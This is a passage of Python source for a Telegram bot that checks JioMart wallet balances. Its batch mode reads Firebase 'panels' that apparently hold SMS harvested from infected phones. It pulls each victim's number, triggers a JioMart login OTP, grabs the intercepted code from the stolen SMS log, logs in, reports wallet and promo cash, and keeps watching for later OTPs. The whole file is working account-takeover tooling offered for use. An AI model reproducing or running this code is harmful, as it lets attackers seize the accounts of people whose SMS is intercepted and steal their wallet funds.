    if card.latest_otp or card.listen_status:
        lines.append("━━━━━━━━━━━━━━━━━━━━━━")
        if card.latest_otp:
            ts_note = f" <i>({esc(card.latest_otp_time)})</i>" if card.latest_otp_time else ""
            lines.append(f"🆕 Latest OTP: {code(card.latest_otp)}{ts_note}")
        if card.listen_status:
            lines.append(esc(card.listen_status))

    if card.show_sms and card.sms_preview:
        lines.append("━━━━━━━━━━━━━━━━━━━━━━")
        lines.append(card.sms_preview)

    return "\n".join(lines)


def esc(text: object) -> str:
    return html.escape(str(text), quote=False)


def code(val: object) -> str:
    """Wrap each value individually in Telegram click-to-copy <code> without linkage."""
    return f"<code>{esc(val)}</code>"


def fmt_amt(val: float) -> str:
    if abs(val - round(val)) < 1e-6:
        return str(int(round(val)))
    return f"{val:.2f}"


def main_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [styled_button("⚡ Single Check (Number)", callback_data=CB_SINGLE_START, style="primary")],
        [styled_button("🔥 Multiple Check (Firebase)", callback_data=CB_MULTI_START, style="success")],
        [styled_button("📖 Format & Guide", callback_data=CB_HELP)],
    ])


def input_wait_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            styled_button("🛑 Abort", callback_data=CB_ABORT, style="danger"),
            styled_button("🏡 Main Menu", callback_data=CB_MENU),
        ]
    ])


def running_abort_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [styled_button("🛑 Abort Scan", callback_data=CB_ABORT, style="danger")]
    ])


def single_otp_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            styled_button("🔁 Resend OTP", callback_data=CB_RESEND_OTP, style="primary"),
            styled_button("📱 Change Number", callback_data=CB_CHANGE_NUM),
        ],
        [
            styled_button("🛑 Abort", callback_data=CB_ABORT, style="danger"),
            styled_button("🏡 Main Menu", callback_data=CB_MENU),
        ],
    ])


def post_scan_kb(current_mode: str) -> InlineKeyboardMarkup:
    retry_label = "♻️ Try Again (Single)" if current_mode == "single" else "♻️ Try Again (Multiple)"
    switch_cb = CB_MULTI_START if current_mode == "single" else CB_SINGLE_START
    switch_label = "🔥 Switch to Multiple" if current_mode == "single" else "⚡ Switch to Single"
    return InlineKeyboardMarkup([
        [styled_button(retry_label, callback_data=f"{CB_RETRY_SAME}:{current_mode}", style="success")],
        [
            styled_button(switch_label, callback_data=switch_cb, style="primary"),
            styled_button("🏡 Main Menu", callback_data=CB_MENU),
        ],
    ])


def welcome_text(first_name: str) -> str:
    name = esc(first_name or "there")
    return (
        f"👑 <b>JioMart Wallet &amp; Auto-Firebase Bot</b> 🚀\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👋 Hey <b>{name}</b>! Ready to check JioMart wallet balances fast.\n\n"
        f"⚡ <b>Single Check</b> ✨\n"
        f"   ↳ Enter a 10-digit number → enter OTP → instant wallet breakdown.\n\n"
        f"🔥 <b>Multiple Check (Auto Firebase)</b> 🤖\n"
        f"   ↳ Paste Firebase URL + Device ID pairs (or upload a <code>.txt</code> file) → auto-extracts number, catches OTP &amp; fetches balance.\n\n"
        f"⭐ <i>Every output field is individually tap-to-copy!</i>\n"
        f"🎯 <b>Choose a mode below to begin:</b>"
    )


def help_text() -> str:
    return (
        f"📖 <b>Format &amp; Usage Guide</b> ⭐\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"⚡ <b>1. Single Check Mode</b>\n"
        f"   • Send any 10-digit Indian number:\n"
        f"     {code('9876543210')} or {code('+919876543210')}\n"
        f"   • Bot sends OTP and asks you to reply with the 4–6 digit OTP.\n"
        f"   • Wrong OTP? You can re-type, click <b>Resend OTP</b>, or <b>Abort</b>.\n\n"
        f"🔥 <b>2. Multiple Check Mode (Firebase)</b>\n"
        f"   • Paste one or more URL + Device ID pairs (or send a <code>.txt</code> file):\n\n"
        f"   {code('https://admin-57-82bb2-default-rtdb.firebaseio.com')}\n"
        f"   {code('ca67cb81fe3d56a1')}\n\n"
        f"   {code('https://another-panel-default-rtdb.firebaseio.com')}\n"
        f"   {code('3a5a3048ab40d2c7')}\n\n"
        f"🛡️ <b>Tips</b>\n"
        f"   • Tap any {code('highlighted value')} in results to copy it.\n"
        f"   • Use <b>🛑 Abort</b> or /cancel anytime to stop a running scan."
    )


def single_prompt_number_text() -> str:
    return (
        f"⚡ <b>Single Check Mode</b> 🔥\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📱 Send the <b>10-digit mobile number</b> to check:\n\n"
        f"✨ Example: {code('9876543210')}"
    )


def single_prompt_otp_text(mobile: str, resent: bool = False) -> str:
    tag = "♻️ <b>OTP Resent!</b>" if resent else "✅ <b>OTP Sent!</b>"
    return (
        f"{tag} 🚀\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📱 Number: {code(mobile)}\n\n"
        f"🔑 Please reply with the <b>JioMart OTP</b> you received:"
    )


def single_result_card(mobile: str, otp: str, wallet: float, promo: float, total: float) -> str:
    return (
        f"🎉 <b>Single Check Complete</b> 🥇\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📱 Number: {code(mobile)}\n"
        f"🔑 OTP: {code(otp)}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🤑 Total Balance: ₹{code(fmt_amt(total))}\n"
        f"💸 Wallet Cash: ₹{code(fmt_amt(wallet))}\n"
        f"⭐ Promo Cash: ₹{code(fmt_amt(promo))}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>Tap any value above to copy!</i>"
    )


def multi_prompt_text() -> str:
    return (
        f"🔥 <b>Multiple Check Mode (Firebase Auto)</b> 🚀\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📥 Paste your <b>Firebase URL + Device ID</b> pairs below "
        f"(or upload a <code>.txt</code> file).\n\n"
        f"🎯 <b>Example Format:</b>\n"
        f"{code('https://admin-57-82bb2-default-rtdb.firebaseio.com')}\n"
        f"{code('ca67cb81fe3d56a1')}\n\n"
        f"✨ <i>You can paste 1 or up to 50 pairs at once!</i>"
    )


def multi_device_success_card(
    idx: int,
    total_count: int,
    url: str,
    dev_id: str,
    phone: str,
    otp: str,
    wallet: float,
    promo: float,
    total: float,
) -> str:
    return (
        f"🎉 <b>[{idx}/{total_count}] Device Complete</b> ✅\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🌐 Panel: {code(url)}\n"
        f"🏷️ Device: {code(dev_id)}\n"
        f"📱 Number: {code(phone)}\n"
        f"🔑 OTP: {code(otp)}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🤑 Total Balance: ₹{code(fmt_amt(total))}\n"
        f"💸 Wallet Cash: ₹{code(fmt_amt(wallet))}\n"
        f"⭐ Promo Cash: ₹{code(fmt_amt(promo))}"
    )


def multi_device_fail_card(
    idx: int,
    total_count: int,
    url: str,
    dev_id: str,
    reason: str,
    phone: Optional[str] = None,
    otp: Optional[str] = None,
) -> str:
    lines = [
        f"❌ <b>[{idx}/{total_count}] Device Failed</b> ⚠️",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🌐 Panel: {code(url)}",
        f"🏷️ Device: {code(dev_id)}",
    ]
    if phone:
        lines.append(f"📱 Number: {code(phone)}")
    if otp:
        lines.append(f"🔑 OTP: {code(otp)}")
    lines.extend([
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🛑 Reason: <i>{esc(reason)}</i>",
    ])
    return "\n".join(lines)


def multi_summary_card(
    total_count: int,
    success_count: int,
    fail_count: int,
    aborted: bool,
    sum_total: float,
    sum_wallet: float,
    sum_promo: float,
    elapsed_secs: float,
) -> str:
    header = "🛑 <b>Batch Scan Aborted</b>" if aborted else "🏁 <b>Batch Scan Complete</b> ✨"
    return (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 Scanned: {code(total_count)}  |  ✅ Success: {code(success_count)}  |  ❌ Failed: {code(fail_count)}\n"
        f"⏰ Time: {code(f'{elapsed_secs:.1f}s')}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🤑 Combined Total: ₹{code(fmt_amt(sum_total))}\n"
        f"💸 Combined Wallet: ₹{code(fmt_amt(sum_wallet))}\n"
        f"📦 Combined Promo: ₹{code(fmt_amt(sum_promo))}"
    )


# ═══════════════════════════════════════════════════════════════
# 6. Per-User State & Telegram Handlers
# ═══════════════════════════════════════════════════════════════
@dataclass
class UserState:
    step: str = "idle"  # idle | single_wait_number | single_wait_otp | multi_wait_input | multi_running
    last_mode: str = "single"
    jm_session: Optional[requests.Session] = None
    mobile: Optional[str] = None
    request_id: Optional[str] = None
    abort_event: Optional[asyncio.Event] = None
    batch_task: Optional[asyncio.Task] = None

    def reset_single_data(self) -> None:
        if self.jm_session is not None:
            try:
                self.jm_session.close()
            except Exception:
                pass
        self.jm_session = None
        self.mobile = None
        self.request_id = None


_USERS: dict[int, UserState] = {}


def get_user(user_id: int) -> UserState:
    if user_id not in _USERS:
        _USERS[user_id] = UserState()
    return _USERS[user_id]


async def safe_send(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    text: str,
    reply_markup=None,
) -> Optional[Message]:
    rendered = apply_premium_emojis(text)
    for attempt in range(2):
        try:
            return await context.bot.send_message(
                chat_id=chat_id,
                text=rendered,
                parse_mode=ParseMode.HTML,
                reply_markup=reply_markup,
                disable_web_page_preview=True,
            )
        except RetryAfter as e:
            if attempt == 0:
                await asyncio.sleep(float(e.retry_after) + 0.5)
                continue
        except Exception as exc:
            logger.warning("safe_send failed: %s", exc)
            return None
    return None


async def safe_edit(
    msg: Optional[Message],
    text: str,
    reply_markup=None,
) -> None:
    if msg is None:
        return
    rendered = apply_premium_emojis(text)
    try:
        await msg.edit_text(
            text=rendered,
            parse_mode=ParseMode.HTML,
            reply_markup=reply_markup,
            disable_web_page_preview=True,
        )
    except BadRequest as e:
        if "message is not modified" in str(e).lower():
            return
        logger.debug("safe_edit BadRequest: %s", e)
    except RetryAfter as e:
        await asyncio.sleep(float(e.retry_after) + 0.5)
        try:
            await msg.edit_text(
                text=rendered,
                parse_mode=ParseMode.HTML,
                reply_markup=reply_markup,
                disable_web_page_preview=True,
            )
        except Exception:
            pass
    except Exception as exc:
        logger.debug("safe_edit failed: %s", exc)


async def trigger_abort(st: UserState) -> bool:
    was_running = st.step == "multi_running"
    if st.abort_event and not st.abort_event.is_set():
        st.abort_event.set()
    if not was_running:
        st.step = "idle"
        st.reset_single_data()
    return was_running


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user or not update.message:
        return
    st = get_user(user.id)
    if st.step == "multi_running":
        await safe_send(
            context,
            update.effective_chat.id,
            "⚠️ <b>A batch scan is currently running.</b>\n"
            "Please abort it first before returning to the main menu.",
            reply_markup=running_abort_kb(),
        )
        return

    st.step = "idle"
    st.reset_single_data()
    await safe_send(
        context,
        update.effective_chat.id,
        welcome_text(user.first_name),
        reply_markup=main_menu_kb(),
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.effective_chat:
        return
    await safe_send(
        context,
        update.effective_chat.id,
        help_text(),
        reply_markup=main_menu_kb(),
    )


async def cmd_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user or not update.effective_chat:
        return
    st = get_user(user.id)
    if st.step == "idle":
        await safe_send(
            context,
            update.effective_chat.id,
            "ℹ️ Nothing active to cancel. Choose a mode below:",
            reply_markup=main_menu_kb(),
        )
        return

    was_running = await trigger_abort(st)
    if was_running:
        await safe_send(
            context,
            update.effective_chat.id,
            "🛑 <b>Abort signal sent!</b> Stopping active tasks...",
        )
    else:
        await safe_send(
            context,
            update.effective_chat.id,
            "🛑 <b>Cancelled!</b>\nWhat would you like to do next?",
            reply_markup=post_scan_kb(st.last_mode),
        )


async def _run_hit_otp_listen(card: HitCardState, msg: Optional[Message]) -> None:
    abort_evt = card.listen_abort
    assert abort_evt is not None
    try:
        otp, msg_key = await wait_for_hit_otp(
            card.url,
            card.msg_path,
            card.before_keys or set(),
            min_ts=card.listen_min_ts,
            abort_event=abort_evt,
            wait_secs=HIT_OTP_WAIT_SECS,
        )
        if abort_evt.is_set():
            card.listening = False
            card.listen_status = "🛑 Listening stopped."
        elif otp:
            if msg_key and card.before_keys is not None:
                card.before_keys.add(msg_key)
            card.latest_otp = otp
            card.latest_otp_time = datetime.now(IST).strftime("%I:%M:%S %p")
            card.listening = False
            card.listen_status = f"✅ Latest OTP captured at {card.latest_otp_time}"
        else:
            card.listening = False
            card.listen_status = f"⏰ No new OTP in {HIT_OTP_WAIT_SECS}s — tap Refresh to listen again"
    except Exception as exc:
        logger.warning("Hit OTP listen error for %s: %s", card.dev_id, exc)
        card.listening = False
        card.listen_status = f"⚠️ Listen error: {type(exc).__name__}"
    finally:
        card.listening = False
        card.listen_abort = None
        await safe_edit(msg, render_hit_card(card), reply_markup=hit_card_kb(card))


async def fetch_recent_sms_preview(card: HitCardState, limit: int = 5) -> str:
    """Fetch ONLY new JioMart OTP SMS that arrived after login (hiding login OTP and unrelated SMS)."""
    node = await fb_get(
        f"{card.url.rstrip('/')}/{card.msg_path}.json",
        params={"orderBy": '"$key"', "limitToLast": "25"},
    )
    if not isinstance(node, dict) or not node:
        return "📜 <b>New JioMart OTPs:</b> <i>No new JioMart OTP after login yet.</i>"

    matches: list[tuple[float, int, str, str]] = []
    for idx, (k, m) in enumerate(node.items()):
        if k in card.login_skip_keys or not isinstance(m, dict):
            continue
        ts = _msg_timestamp(m)
        if ts > 0 and card.login_ts > 0 and ts < (card.login_ts - 2.0):
            continue
        body = msg_body(m)
        sender = str(m.get("sender") or m.get("from") or m.get("address") or "")
        mm = JIOMART_OTP_RE.search(body)
        otp: Optional[str] = None
        if mm:
            otp = mm.group(1)
        elif JIOMART_SENDER_RE.search(sender) or "jiomart" in body.lower():
            dm = _OTP_DIGITS_RE.search(body)
            if dm:
                otp = dm.group(1)
        if not otp or otp == card.login_otp:
            continue
        matches.append((ts, idx, otp, body.replace("\n", " ")))

    matches.sort(key=lambda x: (x[0], x[1]), reverse=True)
    top = matches[:limit]
    if not top:
        return "📜 <b>New JioMart OTPs:</b> <i>No new JioMart OTP after login yet.</i>"

    lines = ["📜 <b>New JioMart OTPs (Post-Login):</b>"]
    for i, (ts, _, otp, _) in enumerate(top, 1):
        ts_str = ""
        if ts > 0:
            try:
                ts_str = f" <i>({datetime.fromtimestamp(ts, IST).strftime('%I:%M:%S %p')})</i>"
            except Exception:
                pass
        lines.append(f"<b>{i}.</b> {code(otp)}{ts_str}")
    return "\n".join(lines)


async def _handle_hit_callback(query, data: str) -> None:
    parts = data.split(":", 2)
    if len(parts) != 3:
        return
    action = f"{parts[0]}:{parts[1]}"
    hit_id = parts[2]
    card = _HIT_CARDS.get(hit_id)
    if not card:
        try:
            await query.answer("⚠️ This hit card expired (bot restarted). Please re-scan.", show_alert=True)
        except Exception:
            pass
        return

    if action == CB_HIT_TOGGLE:
        card.is_done = not card.is_done
        await safe_edit(query.message, render_hit_card(card), reply_markup=hit_card_kb(card))
        return

    if action == CB_HIT_SMS:
        if card.show_sms:
            card.show_sms = False
            await safe_edit(query.message, render_hit_card(card), reply_markup=hit_card_kb(card))
        else:
            card.show_sms = True
            card.sms_preview = "🕒 <i>Checking new JioMart OTPs...</i>"
            await safe_edit(query.message, render_hit_card(card), reply_markup=hit_card_kb(card))
            card.sms_preview = await fetch_recent_sms_preview(card)
            await safe_edit(query.message, render_hit_card(card), reply_markup=hit_card_kb(card))
        return

    if action == CB_HIT_STOP:
        if card.listen_abort and not card.listen_abort.is_set():
            card.listen_abort.set()
        return

    if action in (CB_HIT_LISTEN, CB_HIT_REFRESH):
        if card.listening:
            return
        card.listening = True
        card.listen_abort = asyncio.Event()
        if action == CB_HIT_LISTEN or card.before_keys is None:
            _, before_keys = await snapshot_msg_keys(card.url, card.dev_id, card.msg_path)
            card.before_keys = before_keys
            card.listen_min_ts = time.time()
            card.listen_status = f"🕒 Listening for new OTP ({HIT_OTP_WAIT_SECS}s)..."
        else:
            card.listen_status = f"🔁 Refreshing & listening ({HIT_OTP_WAIT_SECS}s)..."

        await safe_edit(query.message, render_hit_card(card), reply_markup=hit_card_kb(card))
        asyncio.create_task(_run_hit_otp_listen(card, query.message))
        return


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    if not query or not query.data or not update.effective_user:
        return
    await query.answer()

    user = update.effective_user
    chat_id = query.message.chat_id
    st = get_user(user.id)
    data = query.data

    if data.startswith("hit:"):
        await _handle_hit_callback(query, data)
        return

    if data == CB_ABORT:
        was_running = await trigger_abort(st)
        if was_running:
            await safe_edit(
                query.message,
                "🛑 <b>Aborting scan...</b> Please wait a moment for active requests to stop.",
            )
        else:
            await safe_edit(
                query.message,
                "🛑 <b>Action Aborted.</b>\nChoose an option below:",
                reply_markup=post_scan_kb(st.last_mode),
            )
        return

    if st.step == "multi_running":
        await safe_send(
            context,
            chat_id,
            "⚠️ <b>A batch scan is still running.</b>\nAbort it first to switch modes.",
            reply_markup=running_abort_kb(),
        )
        return

    if data == CB_MENU:
        st.step = "idle"
        st.reset_single_data()
        await safe_edit(
            query.message,
            welcome_text(user.first_name),
            reply_markup=main_menu_kb(),
        )
        return

    if data == CB_HELP:
        await safe_edit(
            query.message,
            help_text(),
            reply_markup=main_menu_kb(),
        )
        return

    if data == CB_SINGLE_START or data == f"{CB_RETRY_SAME}:single":
        st.reset_single_data()
        st.step = "single_wait_number"
        st.last_mode = "single"
        await safe_edit(
            query.message,
            single_prompt_number_text(),
            reply_markup=input_wait_kb(),
        )
        return

    if data == CB_MULTI_START or data == f"{CB_RETRY_SAME}:multi":
        st.reset_single_data()
        st.step = "multi_wait_input"
        st.last_mode = "multi"
        await safe_edit(
            query.message,
            multi_prompt_text(),
            reply_markup=input_wait_kb(),
        )
        return

    if data == CB_CHANGE_NUM:
        st.reset_single_data()
        st.step = "single_wait_number"
        st.last_mode = "single"
        await safe_edit(
            query.message,
            single_prompt_number_text(),
            reply_markup=input_wait_kb(),
        )
        return

    if data == CB_RESEND_OTP:
        if not st.mobile:
            st.step = "single_wait_number"
            await safe_edit(
                query.message,
                "⚠️ Session expired. Please enter the mobile number again:",
                reply_markup=input_wait_kb(),
            )
            return

        await safe_edit(query.message, f"⏳ Resending OTP to {code(st.mobile)}...")
        st.jm_session = new_jm_session()
        res = await jm_send_otp(st.jm_session, st.mobile)
        if not res.ok or not res.request_id:
            err = res.error or "Failed to send OTP."
            st.step = "idle"
            st.reset_single_data()
            await safe_edit(
                query.message,
                f"❌ <b>OTP Resend Failed</b>\n\n🚫 <i>{esc(err)}</i>",
                reply_markup=post_scan_kb("single"),
            )
            return

        st.request_id = res.request_id
        st.step = "single_wait_otp"
        await safe_edit(
            query.message,
            single_prompt_otp_text(st.mobile, resent=True),
            reply_markup=single_otp_kb(),
        )
        return


async def on_text_message(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_user or not update.message.text:
        return

    user = update.effective_user
    chat_id = update.effective_chat.id
    text = update.message.text.strip()
    st = get_user(user.id)

    if st.step == "multi_running":
        await safe_send(
            context,
            chat_id,
            "⏳ <b>Batch scan in progress...</b>\nUse the button below to abort if needed.",
            reply_markup=running_abort_kb(),
        )
        return

    if st.step == "idle":
        pair_check = parse_firebase_pairs(text)
        if pair_check.pairs:
            st.last_mode = "multi"
            await _start_batch_scan(context, chat_id, st, pair_check.pairs, pair_check.skipped_lines)
            return
        mob, _ = parse_mobile(text)
        if mob:
            st.last_mode = "single"
            await _handle_single_number(context, chat_id, st, text)
            return
        await safe_send(
            context,
            chat_id,
            "👋 Please choose a mode below (or paste a 10-digit number / Firebase URL+Device ID pair):",
            reply_markup=main_menu_kb(),
        )
        return

    if st.step == "single_wait_number":
        await _handle_single_number(context, chat_id, st, text)
        return

    if st.step == "single_wait_otp":
        await _handle_single_otp(context, chat_id, st, text)
        return

    if st.step == "multi_wait_input":
        await _handle_multi_input(context, chat_id, st, text)
        return


async def on_document_message(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_user or not update.message.document:
        return

    user = update.effective_user
    chat_id = update.effective_chat.id
    doc = update.message.document
    st = get_user(user.id)

    if st.step == "multi_running":
        await safe_send(
            context,
            chat_id,
            "⏳ <b>Batch scan in progress...</b>\nAbort it first before uploading a new file.",
            reply_markup=running_abort_kb(),
        )
        return

    if doc.file_size and doc.file_size > 512 * 1024:
        await safe_send(
            context,
            chat_id,
            "❌ File is too large (max 512 KB). Please upload a smaller <code>.txt</code> file.",
            reply_markup=input_wait_kb(),
        )
        return

    try:
        tg_file = await doc.get_file()
        raw_bytes = await tg_file.download_as_bytearray()
        content = raw_bytes.decode("utf-8", errors="replace")
    except Exception as exc:
        await safe_send(
            context,
            chat_id,
            f"❌ Could not read file: <i>{esc(exc)}</i>",
            reply_markup=input_wait_kb(),
        )
        return

    st.last_mode = "multi"
    await _handle_multi_input(context, chat_id, st, content)


async def _handle_single_number(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    raw_text: str,
) -> None:
    mobile, err = parse_mobile(raw_text)
    if err or not mobile:
        await safe_send(
            context,
            chat_id,
            f"⚠️ <b>Invalid Mobile Number</b>\n{err}",
            reply_markup=input_wait_kb(),
        )
        return

    status_msg = await safe_send(
        context,
        chat_id,
        f"⏳ Sending JioMart OTP to {code(mobile)}...",
    )

    st.reset_single_data()
    st.mobile = mobile
    st.jm_session = new_jm_session()
    res = await jm_send_otp(st.jm_session, mobile)

    if not res.ok or not res.request_id:
        err_msg = res.error or "JioMart send-OTP failed."
        st.step = "idle"
        st.reset_single_data()
        await safe_edit(
            status_msg,
            f"❌ <b>Failed to Send OTP</b>\n"
            f"📱 Number: {code(mobile)}\n"
            f"🚫 Reason: <i>{esc(err_msg)}</i>",
            reply_markup=post_scan_kb("single"),
        )
        return

    st.request_id = res.request_id
    st.step = "single_wait_otp"
    await safe_edit(
        status_msg,
        single_prompt_otp_text(mobile),
        reply_markup=single_otp_kb(),
    )


async def _handle_single_otp(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    raw_text: str,
) -> None:
    otp, err = parse_otp(raw_text)
    if err or not otp:
        await safe_send(
            context,
            chat_id,
            f"⚠️ <b>Invalid OTP</b>\n{err}",
            reply_markup=single_otp_kb(),
        )
        return

    if not st.jm_session or not st.request_id or not st.mobile:
        st.step = "single_wait_number"
        st.reset_single_data()
        await safe_send(
            context,
            chat_id,
            "⚠️ Session expired. Please enter the mobile number again:",
            reply_markup=input_wait_kb(),
        )
        return

    status_msg = await safe_send(
        context,
        chat_id,
        f"🔐 Verifying OTP {code(otp)} for {code(st.mobile)}...",
    )

    vres = await jm_verify_otp(st.jm_session, otp, st.request_id)
    if not vres.ok or not vres.jwt:
        err_msg = vres.error or "OTP verification failed."
        if vres.can_retry_otp:
            await safe_edit(
                status_msg,
                f"❌ <b>OTP Rejected</b>\n"
                f"🚫 <i>{esc(err_msg)}</i>\n\n"
                f"🔐 Please re-enter the correct OTP, or tap <b>Resend OTP</b>:",
                reply_markup=single_otp_kb(),
            )
            return

        mobile = st.mobile
        st.step = "idle"
        st.reset_single_data()
        await safe_edit(
            status_msg,
            f"❌ <b>Verification Failed</b>\n"
            f"📱 Number: {code(mobile)}\n"
            f"🚫 Reason: <i>{esc(err_msg)}</i>",
            reply_markup=post_scan_kb("single"),
        )
        return

    await safe_edit(
        status_msg,
        f"💰 Fetching JioMart wallet balance for {code(st.mobile)}...",
    )

    bres = await jm_fetch_balance(st.jm_session, vres.jwt)
    mobile = st.mobile
    st.step = "idle"
    st.reset_single_data()

    if not bres.ok:
        await safe_edit(
            status_msg,
            f"❌ <b>Wallet Fetch Failed</b>\n"
            f"📱 Number: {code(mobile)}\n"
            f"🔐 OTP: {code(otp)}\n"
            f"🚫 Reason: <i>{esc(bres.error or 'Unknown error')}</i>",
            reply_markup=post_scan_kb("single"),
        )
        return

    await safe_edit(
        status_msg,
        single_result_card(mobile, otp, bres.wallet, bres.promo, bres.total),
        reply_markup=post_scan_kb("single"),
    )


async def _handle_multi_input(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    raw_text: str,
) -> None:
    parsed = parse_firebase_pairs(raw_text)
    if not parsed.pairs:
        await safe_send(
            context,
            chat_id,
            f"⚠️ <b>No valid Firebase URL + Device ID pairs found.</b>\n\n"
            f"🧩 <b>Expected format:</b>\n"
            f"{code('https://admin-57-82bb2-default-rtdb.firebaseio.com')}\n"
            f"{code('ca67cb81fe3d56a1')}",
            reply_markup=input_wait_kb(),
        )
        return

    pairs = parsed.pairs
    if len(pairs) > MAX_BATCH_SIZE:
        pairs = pairs[:MAX_BATCH_SIZE]
        await safe_send(
            context,
            chat_id,
            f"ℹ️ Batch capped at <b>{MAX_BATCH_SIZE}</b> devices for stability. Processing the first {MAX_BATCH_SIZE}.",
        )

    await _start_batch_scan(context, chat_id, st, pairs, parsed.skipped_lines)


async def _start_batch_scan(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    pairs: list[tuple[str, str]],
    skipped_lines: list[str],
) -> None:
    st.reset_single_data()
    st.step = "multi_running"
    st.last_mode = "multi"
    st.abort_event = asyncio.Event()

    if skipped_lines:
        preview = "\n".join(f"• <code>{esc(x[:60])}</code>" for x in skipped_lines[:5])
        extra = f"\n<i>...and {len(skipped_lines) - 5} more</i>" if len(skipped_lines) > 5 else ""
        await safe_send(
            context,
            chat_id,
            f"⚠️ <b>Skipped {len(skipped_lines)} unrecognized line(s):</b>\n{preview}{extra}",
        )

    st.batch_task = asyncio.create_task(_run_batch(context, chat_id, st, pairs))


async def _run_batch(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    pairs: list[tuple[str, str]],
) -> None:
    t0 = time.monotonic()
    total_count = len(pairs)
    abort_event = st.abort_event
    assert abort_event is not None

    stages: list[str] = ["🕒 Queued"] * total_count
    results: list[dict] = []
    results_lock = asyncio.Lock()

    dash_msg = await safe_send(
        context,
        chat_id,
        _render_dashboard(pairs, stages, total_count),
        reply_markup=running_abort_kb(),
    )

    last_dash_update = 0.0
    dash_lock = asyncio.Lock()

    async def update_dash(force: bool = False) -> None:
        nonlocal last_dash_update
        now = time.monotonic()
        if not force and (now - last_dash_update) < 1.2:
            return
        async with dash_lock:
            now = time.monotonic()
            if not force and (now - last_dash_update) < 1.2:
                return
            last_dash_update = now
            await safe_edit(
                dash_msg,
                _render_dashboard(pairs, stages, total_count),
                reply_markup=None if abort_event.is_set() else running_abort_kb(),
            )

    sem = asyncio.Semaphore(BATCH_CONCURRENCY)

    async def process_one(idx: int, url: str, dev_id: str) -> None:
        pos = idx - 1
        async with sem:
            if abort_event.is_set():
                stages[pos] = "🛑 Aborted"
                return

            stages[pos] = "🔍 Locating device..."
            await update_dash()
            located = await locate_device(url, dev_id, abort_event=abort_event)
            if abort_event.is_set():
                stages[pos] = "🛑 Aborted"
                return

            meta = located["meta"]
            msg_path = located["msg_path"]
            if meta is None:
                stages[pos] = "❌ Not found"
                await update_dash()
                await safe_send(
                    context,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id,
                        "Device ID not found in any known panel root.",
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            stages[pos] = "📱 Extracting phone..."
            await update_dash()
            phone = await find_phone(url, dev_id, meta)
            if not phone:
                stages[pos] = "❌ No phone"
                await update_dash()
                await safe_send(
                    context,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id,
                        "No mobile number found in metadata or SMS logs.",
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            msg_path, before_keys = await snapshot_msg_keys(url, dev_id, msg_path)

            stages[pos] = f"⬆️ Sending OTP ({phone})..."
            await update_dash()
            sess = new_jm_session()
            try:
                sres = await jm_send_otp(sess, phone)
                if not sres.ok or not sres.request_id:
                    stages[pos] = "❌ OTP send failed"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            sres.error or "JioMart send-OTP returned no request_id.",
                            phone=phone,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                if not msg_path:
                    stages[pos] = "❌ No SMS node"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            "Device has no SMS node (not a panel device or offline).",
                            phone=phone,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                stages[pos] = f"🕒 Waiting OTP ({OTP_WAIT_SECS}s)..."
                await update_dash()
                otp = await wait_for_otp(url, msg_path, before_keys, abort_event=abort_event)
                if abort_event.is_set():
                    stages[pos] = "🛑 Aborted"
                    return
                if not otp:
                    stages[pos] = "⏰ OTP timeout"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            f"No new JioMart OTP SMS arrived within {OTP_WAIT_SECS}s ({msg_path}).",
                            phone=phone,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                stages[pos] = f"🔑 Verifying {otp}..."
                await update_dash()
                vres = await jm_verify_otp(sess, otp, sres.request_id)
                if not vres.ok or not vres.jwt:
                    stages[pos] = "❌ Verify failed"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
